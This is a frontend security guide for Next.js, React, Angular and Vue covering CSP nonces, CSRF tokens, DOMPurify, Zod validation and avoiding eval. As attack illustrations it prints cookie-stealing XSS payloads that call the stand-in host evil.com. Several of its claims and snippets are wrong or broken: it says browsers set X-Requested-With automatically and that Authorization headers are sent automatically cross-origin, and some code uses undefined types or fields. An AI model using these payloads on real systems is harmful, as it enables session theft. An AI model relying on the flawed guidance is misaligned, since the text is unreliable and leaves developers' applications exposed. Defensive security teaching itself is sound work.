# Frontend Security — API Requests & XSS Prevention

Production-grade security patterns for enterprise frontend applications. Covers Next.js, React, Angular, Vue, and TypeScript — with full implementation code and OWASP citations throughout.

> **This document is the security index.** For deep-dives on specific patterns, see:
> - [Security Headers + CSP Nonce (Next.js)](./security/security-headers-csp-nonce-nextjs.md)
> - [CSRF Double-Submit Cookie (Next.js)](./security/csrf-double-submit-cookie-nextjs.md)
> - [Server Actions + Zod Validation (Next.js)](./security/server-actions-zod-validation-nextjs.md)
> - [DOMPurify + React Hooks (React)](./security/dompurify-react-hooks-sanitization.md)
> - [Avoid eval / innerHTML (React)](./security/avoid-eval-innerhtml-code-injection.md)
> - [Zod + React Hook Form (React)](./forms/zod-react-hook-form-schema-validation.md)
> - [Angular Security + DomSanitizer (Angular)](./framework/angular/angular-security-dom-sanitizer-http-interceptors.md)
> - [Vue Security + VeeValidate (Vue)](./framework/vue/vue3-security-dompurify-csrf-vee-validate.md)
> - [Type-Shared Patterns (All Frameworks)](./security/type-shared-security-patterns-csrf-cookie-zod.md)

---

## What It Does

Applies defense-in-depth security across the entire frontend attack surface: browser-enforced CSP headers prevent inline script injection; CSRF double-submit cookies block cross-site request forgery; DOMPurify sanitization neutralizes stored XSS; Zod schema validation prevents malformed/malicious input from reaching business logic; and avoiding `eval`/innerHTML eliminates code injection vectors.

## Why It Matters

```mermaid
flowchart TD
    A["Attacker injects malicious HTML<br/>via comment field, rich text editor,<br/>or API response"] --> B["Without sanitization:<br/>Stored XSS in database<br/>fires on every page load"]
    B --> C["Session cookies exfiltrated<br/>via document.cookie fetch"]
    C --> D["Account takeover,<br/>data theft, fraud"]

    A --> E["User submits form"] --> F["Without Zod validation:<br/>price=tampered, role=admin<br/>reaches business logic"]
    F --> G["Price manipulation,<br/>privilege escalation"]

    A --> H["Attacker lures user to evil.com"] --> I["Without CSRF protection:<br/>Browser auto-sends cookies<br/>to your API on form POST"]
    I --> J["Forged request processed<br/>as legitimate user"]

    J --> K["Order placed, data deleted,<br/>account modified — silently"]

    G --> L["Defense in depth:<br/>Every layer catches the attack"]
    C --> L
    K --> L

    L --> M["CSP: injected script blocked<br/>DOMPurify: HTML stripped<br/>Zod: tampered data rejected<br/>CSRF: forged request rejected"]
    M --> N["Attack fails — application stays safe"]
    style N fill:#ccffcc
```

---

## 1. Content Security Policy (CSP) — Browser-Level XSS Prevention

CSP is an HTTP response header that instructs the browser to only execute scripts from explicitly whitelisted sources and blocks all inline scripts that don't carry a valid cryptographic nonce.

### Why CSP Matters

```
Without CSP:
  Attacker finds XSS in comment field
  Injects: <script>fetch('evil.com?c='+document.cookie)</script>
  Stored in DB → executes on every page view → session stolen

With CSP (nonce-based):
  Every page request gets a unique nonce from middleware
  Inline scripts: <script nonce="abc123">...</script> → allowed
  Attacker injects: <script>...</script> → no nonce → browser blocks it
            → Attack fails silently — script never runs
```

### next.config.ts — Security Headers

```typescript
// next.config.ts
import type { NextConfig } from "next";

const securityHeaders: Array<{ key: string; value: string }> = [
  { key: "X-Content-Type-Options", value: "nosniff" },
  { key: "X-Frame-Options", value: "DENY" },
  { key: "Referrer-Policy", value: "strict-origin-when-cross-origin" },
  {
    key: "Permissions-Policy",
    value: "camera=(), microphone=(), geolocation=(), payment=()",
  },
  {
    key: "Strict-Transport-Security",
    value: "max-age=63072000; includeSubDomains; preload",
  },
  {
    key: "Content-Security-Policy",
    value: [
      "default-src 'none'",
      "script-src 'nonce-{NONCE}' 'strict-dynamic'",
      "style-src 'self' 'unsafe-inline'",
      "img-src 'self' data: https:",
      "font-src 'self'",
      "connect-src 'self' https://api.yourapp.com",
      "frame-ancestors 'none'",
      "base-uri 'self'",
      "form-action 'self'",
      "report-uri https://yourapp.com/api/csp-report",
    ].join("; "),
  },
];

const nextConfig: NextConfig = {
  async headers() {
    return [
      {
        source: "/:path*",
        headers: securityHeaders,
      },
      {
        source: "/api/:path*",
        headers: [
          ...securityHeaders,
          { key: "Cache-Control", value: "no-store, no-cache, must-revalidate" },
        ],
      },
    ];
  },
};

export default nextConfig;
```

### Middleware — Per-Request Nonce Generation

```typescript
// middleware.ts (Edge Runtime)
import { NextResponse } from "next/server";
import type { NextRequest } from "next/server";
import { randomBytes } from "node:crypto";

export function middleware(request: NextRequest) {
  // Generate 32-byte cryptographic nonce — replayed nonces are useless
  const nonce = randomBytes(32).toString("base64");

  const cspHeader = [
    "default-src 'none'",
    `script-src 'nonce-${nonce}' 'strict-dynamic'`,
    "style-src 'self' 'unsafe-inline'",
    "img-src 'self' data: https:",
    "connect-src 'self' https://api.yourapp.com",
    "frame-ancestors 'none'",
  ].join("; ");

  const response = NextResponse.next();

  // Propagate nonce to React via cookie (React 18+ reads this for script tags)
  response.cookies.set("csp-nonce", nonce, {
    httpOnly: false,
    secure: true,
    sameSite: "strict",
    path: "/",
  });
  response.headers.set("Content-Security-Policy", cspHeader);

  return response;
}

export const config = {
  matcher: [
    "/((?!_next/static|_next/image|favicon.ico|api/trpc|.*\\..*$).*)",
  ],
};
```

### Root Layout — Pass Nonce to React

```typescript
// app/layout.tsx
import { cookies } from "next/headers";

export default function RootLayout({ children }: { children: React.ReactNode }) {
  const cookieStore = cookies();
  const nonce = cookieStore.get("csp-nonce")?.value ?? "";

  return (
    <html lang="en">
      <head nonce={nonce} />
      <body>{children}</body>
    </html>
  );
}
```

> 📖 **Docs**: [Next.js Security Headers](https://nextjs.org/docs/app/building-your-application/configuring/content-security-policy) · [MDN CSP](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CSP) · [OWASP CSP Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html)

---

## 2. CSRF Double-Submit Cookie Pattern

Prevents cross-site request forgery by requiring every mutating request to carry a CSRF token both as a cookie and as a custom header. The attacker cannot read the cookie (Same-Origin Policy blocks cross-origin document.cookie access) and cannot set the custom header (cross-origin scripts cannot set `X-CSRF-Token`), so forged requests are rejected.

### CSRF Flow

```mermaid
sequenceDiagram
    participant B as Browser
    participant M as Middleware
    participant A as API / Server Action

    B->>M: GET /dashboard (no CSRF token yet)
    M->>B: Set-Cookie: csrf-token=abc123; SameSite=Strict
    B->>M: POST /api/orders (Cookie: csrf-token=abc123)
    M->>B: Response (next middleware processes)

    Note over B,M: On POST, browser sends cookie automatically
    Note over M,A: Server validates: Cookie token == Header token
```

### Generate + Attach CSRF Token (Middleware)

```typescript
// middleware.ts
import { NextResponse } from "next/server";
import type { NextRequest } from "next/server";
import { randomBytes } from "node:crypto";

const CSRF_COOKIE = "csrf-token";
const CSRF_HEADER = "x-csrf-token";

export function middleware(request: NextRequest) {
  const response = NextResponse.next();

  if (request.cookies.get(CSRF_COOKIE)) {
    // Token exists — use it
    const token = request.cookies.get(CSRF_COOKIE)!.value;
    response.cookies.set(CSRF_COOKIE, token, {
      httpOnly: false,
      secure: true,
      sameSite: "strict",
      path: "/",
      maxAge: 60 * 60 * 8,
    });
    response.headers.set(CSRF_HEADER, token);
  } else {
    // First request — generate new token
    const token = randomBytes(32).toString("hex");
    response.cookies.set(CSRF_COOKIE, token, {
      httpOnly: false,
      secure: true,
      sameSite: "strict",
      path: "/",
      maxAge: 60 * 60 * 8,
    });
    response.headers.set(CSRF_HEADER, token);
  }

  return response;
}
```

### Validate CSRF Token (API Route / Server Action)

```typescript
// lib/csrf/validate.ts
import { NextRequest, NextResponse } from "next/server";

const CSRF_COOKIE = "csrf-token";
const CSRF_HEADER = "x-csrf-token";
const ORIGIN_HEADER = "x-requested-with";

export function validateCsrf(request: NextRequest): NextResponse | null {
  const mutatingMethods = ["POST", "PUT", "PATCH", "DELETE"];
  if (!mutatingMethods.includes(request.method)) return null;

  // Check 1: X-Requested-With header (browsers set this for same-origin XHR/fetch)
  // Cross-origin scripts cannot set this header — blocks most CSRF attacks
  const requestedWith = request.headers.get(ORIGIN_HEADER);
  if (requestedWith !== "XMLHttpRequest") {
    return NextResponse.json({ error: "CSRF validation failed" }, { status: 403 });
  }

  // Check 2: Double-submit — token must be in both cookie and header
  const cookieToken = request.cookies.get(CSRF_COOKIE)?.value;
  const headerToken = request.headers.get(CSRF_HEADER);

  if (!cookieToken || !headerToken) {
    return NextResponse.json({ error: "CSRF token missing" }, { status: 403 });
  }

  // Check 3: Timing-safe comparison — prevents timing attacks
  if (!timingSafeEqual(cookieToken, headerToken)) {
    return NextResponse.json({ error: "CSRF token mismatch" }, { status: 403 });
  }

  return null; // Valid
}

function timingSafeEqual(a: string, b: string): boolean {
  if (a.length !== b.length) return false;
  let result = 0;
  for (let i = 0; i < a.length; i++) result |= a.charCodeAt(i) ^ b.charCodeAt(i);
  return result === 0;
}
```

```typescript
// app/api/orders/route.ts
import { NextRequest, NextResponse } from "next/server";
import { validateCsrf } from "@/lib/csrf/validate";

export async function POST(request: NextRequest) {
  const csrfError = validateCsrf(request);
  if (csrfError) return csrfError;

  const body = await request.json();
  const result = createOrderSchema.safeParse(body);

  if (!result.success) {
    return NextResponse.json(
      { error: "Validation failed", details: result.error.flatten() },
      { status: 400 }
    );
  }

  const order = await db.order.create(result.data);
  return NextResponse.json({ orderId: order.id }, { status: 201 });
}
```

> 📖 **Docs**: [OWASP CSRF Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html) · [MDN SameSite Cookie](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/Cookies)

---

## 3. DOMPurify — Safe HTML Sanitization

`dangerouslySetInnerHTML` in React, `v-html` in Vue, and `innerHTML` in vanilla JS all bypass the framework's automatic escaping. DOMPurify strips dangerous HTML (scripts, event handlers, `javascript:` URLs) before rendering, preserving safe tags.

### Installation + Config

```bash
npm install dompurify
npm install --save-dev @types/dompurify
```

### React Hook — useSanitizedHTML

```typescript
// hooks/useSanitizedHTML.ts
import { useMemo } from "react";
import DOMPurify from "dompurify";

export function useSanitizedHTML(
  html: string,
  config: { forceNewTab?: boolean; extraTags?: string[] } = {}
): string {
  return useMemo(() => {
    if (!html) return "";

    const BASE_TAGS = [
      "b", "i", "u", "em", "strong", "p", "br", "hr",
      "h1", "h2", "h3", "h4", "h5", "h6", "ul", "ol", "li",
      "blockquote", "pre", "code", "a", "img",
      "table", "thead", "tbody", "tr", "th", "td", "div", "span",
    ];

    const BASE_ATTRS = ["href", "target", "rel", "src", "alt", "width", "height", "class", "id"];

    const tags = config.extraTags ? [...BASE_TAGS, ...config.extraTags] : BASE_TAGS;
    const attrs = config.extraAttrs ?? BASE_ATTRS;

    const clean = DOMPurify.sanitize(html, {
      ALLOWED_TAGS: tags,
      ALLOWED_ATTR: attrs,
      RETURN_DOM: false,
      ADD_ATTR: ["rel"],
    });

    if (config.forceNewTab) {
      return clean.replace(
        /<a\s+href="([^"]+)"/g,
        '<a href="$1" target="_blank" rel="noopener noreferrer"'
      );
    }

    return clean;
  }, [html, config.forceNewTab, config.extraTags?.join()]);
}
```

### React Component

```typescript
// components/UserBio.tsx
"use client";

import { useSanitizedHTML } from "@/hooks/useSanitizedHTML";

export function UserBio({ bio, displayName }: { bio: string; displayName: string }) {
  const safeBio = useSanitizedHTML(bio, { forceNewTab: true });

  return (
    <div className="user-bio">
      <h3>{displayName}</h3>
      <div dangerouslySetInnerHTML={{ __html: safeBio }} className="prose" />
    </div>
  );
}
```

### Server-Side Sanitization (Defense in Depth)

```typescript
// lib/sanitize/serverPurify.ts
// Use jsdom + DOMPurify in Next.js server components / API routes
// Sanitize BEFORE writing user HTML to database — never trust raw HTML
export async function sanitizeForStorage(html: string): Promise<string> {
  const { JSDOM } = await import("jsdom");
  const dom = new JSDOM("<!DOCTYPE html>");
  const purify = DOMPurify(dom.window);

  return purify.sanitize(html, {
    ALLOWED_TAGS: ["b", "i", "p", "br", "ul", "ol", "li", "a", "img"],
    ALLOWED_ATTR: ["href", "src", "alt", "class"],
    RETURN_DOM: false,
  });
}
```

> 📖 **Docs**: [DOMPurify](https://github.com/cure53/DOMPurify) · [OWASP XSS Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)

---

## 4. Zod — Input Validation at Every Boundary

Zod schemas define the shape of all data entering your application. Use `z.infer<>` to derive TypeScript types — single source of truth, no duplication. Validate at the form (UX), at the API boundary (security), and before any DB write.

### Shared Schema — Client + Server

```typescript
// schemas/invoice.ts
import { z } from "zod";

export const invoiceItemSchema = z.object({
  id: z.string().uuid(),
  description: z.string().min(5).max(500),
  quantity: z.number().int().positive().max(9999),
  unitPrice: z.number().positive().multipleOf(0.01),
});

export const createInvoiceSchema = z.object({
  clientId: z.string().uuid(),
  invoiceNumber: z.string().regex(/^INV-\d{6}$/, "Must be INV-000000 format"),
  items: z.array(invoiceItemSchema).min(1),
  dueDate: z.coerce.date().refine((d) => d >= new Date(), "Due date must be in the future"),
  notes: z.string().max(1000).optional(),
  totalAmount: z.number().optional(), // Accepted but NEVER trusted
});

export type CreateInvoiceInput = z.infer<typeof createInvoiceSchema>;
export const updateInvoiceSchema = createInvoiceSchema.partial();
export type UpdateInvoiceInput = z.infer<typeof updateInvoiceSchema>;
```

### Server Action — Full Validation Pipeline

```typescript
// app/actions.ts
"use server";

import { createInvoiceSchema, type CreateInvoiceInput } from "@/schemas/invoice";
import { auth } from "@/lib/auth";

export async function createOrder(formData: FormData | Partial<CreateOrderInput>) {
  const session = await auth();
  if (!session?.user) throw new Error("Unauthorized");

  let rawInput: Partial<CreateOrderInput>;
  if (formData instanceof FormData) {
    rawInput = {
      items: JSON.parse(formData.get("items") as string ?? "[]"),
      clientId: formData.get("clientId") as string,
      invoiceNumber: formData.get("invoiceNumber") as string,
      dueDate: new Date(formData.get("dueDate") as string),
    };
  } else {
    rawInput = formData;
  }

  const parsed = createInvoiceSchema.safeParse(rawInput);
  if (!parsed.success) {
    return { success: false, errors: parsed.error.flatten().fieldErrors };
  }

  // NEVER trust totalAmount from client — compute from DB products
  const computedTotal = await computeTotalFromProducts(parsed.data.items);

  const order = await db.$transaction(async (tx) => {
    return tx.order.create({
      data: {
        ...parsed.data,
        totalAmount: computedTotal, // Overwrite client-provided value
        userId: session.user.id,
      },
    });
  });

  return { success: true, orderId: order.id, totalAmount: computedTotal };
}
```

### API Response Validation — Prevent JSON Injection

```typescript
// lib/api/validateResponse.ts
import { z } from "zod";

export function validateResponse<T>(data: unknown, schema: z.Schema<T>) {
  return schema.safeParse(data);
}

// Usage
const userSchema = z.object({
  id: z.string().uuid(),
  email: z.string().email(),
  role: z.enum(["admin", "editor", "viewer"]),
});

const response = await fetch("/api/users/me");
const raw = await response.json();
const result = validateResponse(raw, userSchema);

if (!result.success) {
  // External API returned unexpected shape — could be injection attempt
  throw new Error("Invalid user data from API");
}
```

> 📖 **Docs**: [Zod Schemas](https://zod.dev/?id=primitives) · [Zod .infer](https://zod.dev/?id=infer) · [Zod .refine](https://zod.dev/?id=refine)

---

## 5. Avoiding eval / innerHTML — Code Injection Prevention

Every string that flows into `eval()`, `new Function()`, `setTimeout(string, ...)`, or `innerHTML` becomes executable code. Attackers control strings via form inputs, API responses, config files, and localStorage. Replace all dynamic code execution with safe alternatives.

### Dangerous APIs Audit Checklist

| Dangerous API | Risk | Safe Alternative |
|---|---|---|
| `eval("...")` | Arbitrary JS execution | `JSON.parse()` for data, named functions |
| `new Function("...")` | Same as eval | Named functions, event handlers |
| `setTimeout(string, ...)` | String evaluated as JS | `setTimeout(fn, delay)` with function reference |
| `element.innerHTML = untrusted` | XSS injection | `textContent`, `DOMPurify.sanitize()` |
| `element.outerHTML = untrusted` | Same as innerHTML | Replace element or safe DOM APIs |
| `document.write()` | Immediate script execution | `document.createElement()` + `appendChild()` |
| `insertAdjacentHTML()` | Cannot sanitize per-element | `textContent` or DOMPurify + `appendChild()` |

### Replace eval with Named Functions + Message Passing

```typescript
// ❌ NEVER — eval executes arbitrary code from attacker-controlled strings
const config = "{ dangerous: fetch('evil.com?c='+document.cookie) }";
const result = new Function("return " + config)(); // Attacker wins

// ✅ Safe — data stays as data, no code execution
type DiscountRule =
  | { type: "percentage"; value: number }
  | { type: "fixed"; value: number }
  | { type: "tiered"; tiers: Tier[]; threshold: number };

function calculateDiscount(rules: DiscountRule[], userId: string): number {
  const rule = rules.find((r) => r.userId === userId);
  if (!rule) return 0;
  switch (rule.type) {
    case "percentage": return rule.value / 100;
    case "fixed": return rule.value;
    case "tiered": return applyTiered(rule.tiers, rule.threshold);
    default: return 0;
  }
}
```

### Replace innerHTML with Safe DOM APIs

```typescript
// ❌ NEVER — innerHTML interprets string as HTML
el.innerHTML = userComment; // <img onerror=alert(1)> → executes

// ✅ Safe — textContent treats everything as text, no HTML interpretation
const authorEl = document.createElement("strong");
authorEl.textContent = author; // < > & auto-escaped

// ✅ For rich HTML — DOMPurify first, then innerHTML on detached element
const clean = DOMPurify.sanitize(htmlContent, {
  ALLOWED_TAGS: ["b", "i", "p", "br", "ul", "ol", "li", "a", "img"],
  ALLOWED_ATTR: ["href", "src", "alt"],
});
const div = document.createElement("div");
div.innerHTML = clean; // clean is already sanitized
```

### React — Safe Pattern

```typescript
// ❌ NEVER — raw HTML without DOMPurify
function Comment({ html }: { html: string }) {
  return <div dangerouslySetInnerHTML={{ __html: html }} />;
}

// ✅ Safe — DOMPurify sanitizes before dangerouslySetInnerHTML
function Comment({ html }: { html: string }) {
  const safe = useSanitizedHTML(html);
  return <div dangerouslySetInnerHTML={{ __html: safe }} />;
}

// ✅ Safest — if content doesn't need HTML, use text
function CommentText({ text }: { text: string }) {
  return <div>{text}</div>; // React escapes automatically
}
```

> 📖 **Docs**: [OWASP XSS Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html) · [MDN innerHTML](https://developer.mozilla.org/en-US/docs/Web/API/Element/innerHTML)

---

## 6. Angular Security — DomSanitizer + HTTP Interceptors

### DomSanitizer — bypassSecurityTrustHtml

```typescript
// angular.component.ts
import { Component } from "@angular/core";
import { DomSanitizer, SafeHtml } from "@angular/platform-browser";

@Component({
  selector: "app-user-profile",
  template: `<div [innerHTML]="sanitizedBio"></div>`,
})
export class UserProfileComponent {
  sanitizedBio: SafeHtml = "";

  constructor(private sanitizer: DomSanitizer) {}

  sanitizeBio(rawHtml: string): SafeHtml {
    // Step 1: sanitize — removes dangerous parts (scripts, event handlers)
    const cleaned = this.sanitizer.sanitize(1, rawHtml) ?? "";
    // Step 2: bypassSecurityTrustHtml — explicitly trust the cleaned HTML
    return this.sanitizer.bypassSecurityTrustHtml(cleaned);
  }
}
```

### HTTP Interceptor — Auth + CSRF

```typescript
// auth.interceptor.ts
import { HttpInterceptorFn } from "@angular/common/http";

export const authInterceptor: HttpInterceptorFn = (req, next) => {
  const token = getAccessToken();
  const csrfToken = getCsrfToken();

  const authReq = req.clone({
    setHeaders: {
      ...(token ? { Authorization: `Bearer ${token}` } : {}),
      ...(csrfToken ? { "X-CSRF-Token": csrfToken } : {}),
      "X-Requested-With": "XMLHttpRequest",
    },
    withCredentials: true,
  });

  return next(authReq).pipe(
    catchError((err) => {
      if (err.status === 403) logoutAndRedirect();
      return throwError(() => err);
    })
  );
};
```

### Route Guard

```typescript
// auth.guard.ts
import { CanActivateFn } from "@angular/router";

export const authGuard: CanActivateFn = (route, state) => {
  const auth = inject(AuthService);
  if (!auth.isAuthenticated()) {
    inject(Router).navigate(["/login"], {
      queryParams: { returnUrl: state.url },
    });
    return false;
  }

  const required = route.data["requiredPermission"] as string | undefined;
  if (required && !inject(PermissionService).has(required)) {
    return false;
  }

  return true;
};

// app.routes.ts
// { path: 'admin', canActivate: [authGuard, permissionGuard('admin:access')] }
```

> 📖 **Docs**: [Angular DomSanitizer](https://angular.dev/api/platform-browser/DomSanitizer) · [Angular HTTP Interceptors](https://angular.io/guide/http-interceptors)

---

## 7. Vue 3 Security — DOMPurify + VeeValidate + Navigation Guards

### v-html with DOMPurify

```typescript
// composables/useSanitize.ts
import DOMPurify from "dompurify";

export function useSanitize() {
  const config = {
    ALLOWED_TAGS: ["b", "i", "em", "strong", "p", "br", "ul", "ol", "li", "a", "img"],
    ALLOWED_ATTR: ["href", "src", "alt", "class"],
  };

  function sanitize(html: string): string {
    return DOMPurify.sanitize(html, config);
  }

  return { sanitize };
}
```

```vue
<!-- Vue component -->
<script setup>
import { computed } from "vue";
import { useSanitize } from "@/composables/useSanitize";

const props = defineProps<{ content: string; author: string }>();
const { sanitize } = useSanitize();
const safeContent = computed(() => sanitize(props.content));
</script>

<template>
  <article>
    <strong>{{ author }}</strong>
    <!-- v-html renders HTML — only after DOMPurify sanitization -->
    <div v-html="safeContent" />
  </article>
</template>
```

### Vue Router Navigation Guards

```typescript
// router/index.ts
router.beforeEach((to, from, next) => {
  const auth = useAuthStore();

  if (to.meta.public) return next();
  if (to.meta.requiresAuth && !auth.isAuthenticated) {
    return next({ name: "login", query: { returnUrl: to.fullPath } });
  }
  if (to.meta.requiredPermission && !usePermissionStore().has(to.meta.requiredPermission)) {
    return next({ name: "unauthorized" });
  }
  next();
});
```

> 📖 **Docs**: [Vue Router Navigation Guards](https://router.vuejs.org/guide/advanced/navigation-guards) · [VeeValidate toTypedSchema](https://vee-validate.logaretm.com/v4/guide/composition-api/typed-schema/)

---

## Key Insight

> **Security is only as strong as the weakest validation at a data boundary.** A Zod schema on the client is for UX; on the server it's for security; CSP nonce prevents runtime injection; DOMPurify neutralizes stored XSS; and avoiding `eval` eliminates code execution vectors. No single layer is sufficient — you must layer all of them, because each layer catches what the others miss.

---

## Anti-Patterns

| Anti-Pattern | Problem | Solution |
|---|---|---|
| `script-src 'unsafe-inline'` in CSP without nonce | CSP allows any inline script — injected `<script>` tags execute | Use `'nonce-{value}'` with per-request nonce generation in middleware |
| CSRF token only in Authorization header | Authorization is sent automatically on cross-origin requests | Use `X-CSRF-Token` custom header + SameSite=Strict cookie |
| `dangerouslySetInnerHTML` without DOMPurify | All HTML passed through unfiltered — stored XSS executes | Always pipe through `DOMPurify.sanitize()` first |
| Storing tokens in `localStorage` | XSS can read localStorage and exfiltrate all tokens | Use `httpOnly` cookies — client JS cannot read them |
| `new Function()` or `eval()` for dynamic code | Attacker-controlled config string becomes executable JS | Use named functions, lookup tables, or Web Workers with zero DOM access |
| Wildcard CORS (`Access-Control-Allow-Origin: *`) | Any website can call your API on the user's behalf | Whitelist specific origins; use `credentials: true` with explicit origin |
| SameSite=Lax on auth cookies | Cross-origin form POST sends the cookie — CSRF possible | Use `SameSite=Strict` + explicit CSRF token for state-changing APIs |
| Trusting client-provided price/total | Attacker modifies hidden fields to set price: 1 | Always compute totals server-side from product DB records |
| No Zod validation in Server Actions | Client validation can be bypassed with curl/Postman | Validate with Zod in every Server Action before any mutation |
| `innerHTML` with user input in vanilla JS | XSS payload executes immediately | Use `textContent`, DOMPurify, or React's `dangerouslySetInnerHTML` with sanitization |
| Forgetting `frame-ancestors` in CSP | Clickjacking possible if your app is embedded in a malicious iframe | Set `frame-ancestors 'none'` to block all framing |
| Using MD5/SHA1 for token generation | Broken hash functions — trivial to find collisions | Use `crypto.randomBytes(32)` — cryptographically secure RNG only |